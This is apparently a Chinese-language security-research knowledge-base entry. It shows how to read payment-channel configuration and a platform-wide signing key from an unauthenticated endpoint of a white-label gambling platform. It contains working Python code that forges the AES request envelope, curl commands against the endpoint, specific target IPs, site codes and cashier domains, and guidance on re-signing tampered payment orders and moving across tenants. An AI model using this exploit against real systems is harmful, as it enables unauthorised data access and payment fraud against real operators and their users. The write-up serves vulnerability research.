# WG-lobby 系白标资金盘 `/hall/api/finance/pay/NOPayList` 匿名读全量充值通道清单

## 适用面

白标赌场 / 资金盘（rolldown+Vite SPA 前端 + `/hall/api/**` Go BFF 网关 + siteCode 白标）。
同一套系统的站点通常只改 `siteCode` 和落地域名，接口形态完全一致，本方法可横向平移。

与知识库中 `sitecode3316-hall-finance-paytypev4-signkey-unauth`（payTypeV4 / payCategoryChannelList）
是**同一套系统的不同端点**：那条泄露 `signKey` 与 `payplatformid`（读侧配置），本条泄露
`channelId / merchCode / merchAgentId` 与租户专属 `paysubmit` 现金页 URL（下单素材），两条互为补充。

## 前置条件

1. `/hall/api` 网关可达（源站 IP 直连，或解析到同一 IP 的落地域名）。
2. 请求头 `siteCode: <租户号>`。
3. 请求头 `currency: <该租户启用币种>`（服务端的放行开关之一；3532/2120 用 `CNY`，1978 用 `CNY` 或 `USDT`）。
4. 无需账号、token、Cookie、设备态。
5. 请求体必须是加密信封，但不能随便填 —— 用**匿名接口自己下发的 staticToken** 派生密钥。

## 加密信封参数

```
token   = GET /hall/api/gohal/getSysInfo?os_type=4 的 data.token（三租户同一全局值）
k1      = md5(token + md5hex(token))[2:18]      # 16 字节（hex 字符串切片）
iv      = 5421698523412578                      # 固定 16 字节字符串
算法    = AES-128-CBC + ZeroPadding，输出 base64
```

Python 最小实现：

```python
import base64, hashlib, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def k1_of(token: str) -> bytes:
    return hashlib.md5((token + hashlib.md5(token.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(token: str, obj=None) -> str:
    raw = json.dumps(obj if obj is not None else {}, separators=(',', ':')).encode()
    raw += b'\x00' * ((16 - len(raw) % 16) % 16)          # ZeroPadding
    c = AES.new(k1_of(token), AES.MODE_CBC, b'5421698523412578')
    return base64.b64encode(c.encrypt(raw)).decode()

def dec(token: str, b64: str) -> dict:
    c = AES.new(k1_of(token), AES.MODE_CBC, b'5421698523412578')
    return json.loads(c.decrypt(base64.b64decode(b64)).rstrip(b'\x00').decode())
```

## 复现步骤

### 1) 匿名取 staticToken

```bash
curl -sk --noproxy '*' 'https://<HOST>/hall/api/gohal/getSysInfo?os_type=4' \
  -H 'siteCode: <租户号>' -H 'currency: CNY' \
  -H 'domain: <落地域名>' -H 'language: zh-CN'
```

预期 200：

```json
{"code":1,"msg":"返回成功","data":{"token":"<REDACTED>","site_status":0,"auto_visitor_login_web":1}}
```

### 2) 打 NOPayList（核心）

```bash
BODY=$(python3 -c "import sys;sys.path.insert(0,'.');from poc import enc;print(enc('<TOKEN>',{}))")

curl -sk --noproxy '*' -X POST 'https://<HOST>/hall/api/finance/pay/NOPayList' \
  -H 'siteCode: <租户号>' \
  -H 'currency: CNY' \
  -H 'x-data-mode: chipher' \
  -H 'content-type: application/json' \
  --data-raw "$BODY"
```

预期 200（明文，未加密回包）：

```json
{"code":1,"msg":"返回成功","data":{
  "url":"https://<租户现金页域名>/pay/paysubmit/<siteCode>",
  "onlineOrderEffectiveTime":1800,
  "list":[
    {"channelId":"2640586","merchCode":"usdtnowalletpay","merchAgentId":1931331,
     "categoryId":..., "payCurrency":"USDT","minRechargeLimit":7,"maxRechargeLimit":5000000},
    {"channelId":"2130596","merchCode":"walletpay","merchAgentId":1511331, ...}
  ],
  "count":6,
  "originCount":25,
  "signKey":"<32位hex，已脱敏>"
}}
```

判据：`code=1` 且 `data.list[]` 每项同时具备 `channelId`（字符串）、`merchCode`、`merchAgentId`（整数）、
`payCurrency`、`minRechargeLimit/maxRechargeLimit`；`data.url` 是该租户专属现金页根地址；
`data.signKey` 与 `siteCode` 无关地恒定（平台级密钥）。

### 3) 交叉验证 signKey

```bash
curl -sk --noproxy '*' 'https://<HOST>/hall/api/finance/payTypeV5?osType=4' \
  -H 'siteCode: <租户号>' -H 'currency: CNY'
```

→ `{"code":1,"data":{"signKey":"<32位hex>","sign_key":"<同上>"}}`，与 NOPayList 回包一致
即证明是平台级共享签名密钥，而非单租户配置。

### 4) 横向（换 siteCode）

按 `siteCode + 对应 currency` 逐租户重打。同套系统的 `data.list` 字段一致，只改数值。

实测样例（2026-11-08，脱敏）：

| siteCode | 网关 | currency | count/originCount | 代表通道 | 现金页 |
|---|---|---|---|---|---|
| 3532 | 153.43.176.42 | CNY | 6 / 25 | channelId 2640586，usdtnowalletpay，merchAgentId 1931331，max 5,000,000 USDT | d3lte62rhi9tfu.cloudfront.net/pay/paysubmit/3532 |
| 1978 | 146.103.68.121 | USDT | 1 / 4 | channelId 90562，usdtnowalletpay，merchAgentId 101329，max 10,000,000 USDT | 0919.houduanjiasu-ub.abpah.cc/pay/paysubmit/1978 |
| 2120 | 153.43.179.62 | CNY | 15+ | channelId 270568，usdtnowalletpay，merchAgentId 191335 | houduanjiasu.7729houduanjiasuyuming.com/pay/paysubmit/2120 |

## 利用链定位

- `channelId / merchCode / merchAgentId / categoryId / 限额` = 构造充值下单体的直接素材；
- `signKey`（32 位 hex）用于 `Sign-key = md5(业务参数串 + "&key=" + signKey)`，可离线对篡改过的
  金额/通道/回调参数重算签名；
- `data.url` 给出该租户独立现金页（`paysubmit/<siteCode>`），可绕过主站风控单独打充值链路；
- 含 USDT-TRC20 直充通道（`usdtnowalletpay`），单笔上限实测最高 10,000,000 USDT。

**边界（必须记住）**：写/订单侧仍需成员态。实测三租户 `offlineOrderV4 / V3`、`payplatformlistV4`
统一回 `41050「您的账号无权限」`，`bankInfo` 明确回「试玩账号无权限」。
所以本条泄露的是"完整下单素材 + 签名密钥"，不是直接下单/提现权。

## 判据 / 失败排查

| 现象 | 含义 | 处理 |
|---|---|---|
| 200 + `code:1` + `data.list[]` 有 channelId/merchCode | 成立 | 记录全部通道 + url + signKey，换 siteCode 横向 |
| `410099` / `41000` / `currency closed` | `currency` 头不是该租户币种 | 换 CNY / USDT / TRX 逐个试 |
| `41050 您的账号无权限` | 打到了写侧（offlineOrder 等），不是本条 | 回到读侧 NOPayList |
| 返回 HTML / SPA 外壳 / 与请求无关页面 | 命中代理页或 nginx 兜底 | 加 `--noproxy '*'`；核对 Host/SNI 与落地域名一致 |
| 200 但 `code` 为业务错误（如解密失败类） | 请求体信封不对 | 确认 k1 = md5(token+md5hex(token))[2:18]、IV=5421698523412578、ZeroPadding、base64；`x-data-mode: chipher` 拼写别错 |
| 解密乱码 | 拿错 token（同名不同租户） | 用本次 getSysInfo 返回的 token 重算 k1 |

## 负控（避免误报）

1. 去掉 `currency` 头 → 返回设备态错误码，说明 currency 头确实旁路了设备态门禁；
2. 同一路径 POST 任意未加密明文 `{}`（不带 `x-data-mode: chipher`）→ 加密校验失败，
   证明"匿名"并非接口完全无校验，而是校验的是**匿名可取的自签发 token**；
3. 检查响应头 `Age/ETag` 与 body 内 siteCode，排除 CDN/网关缓存造成的跨租户同一响应假象。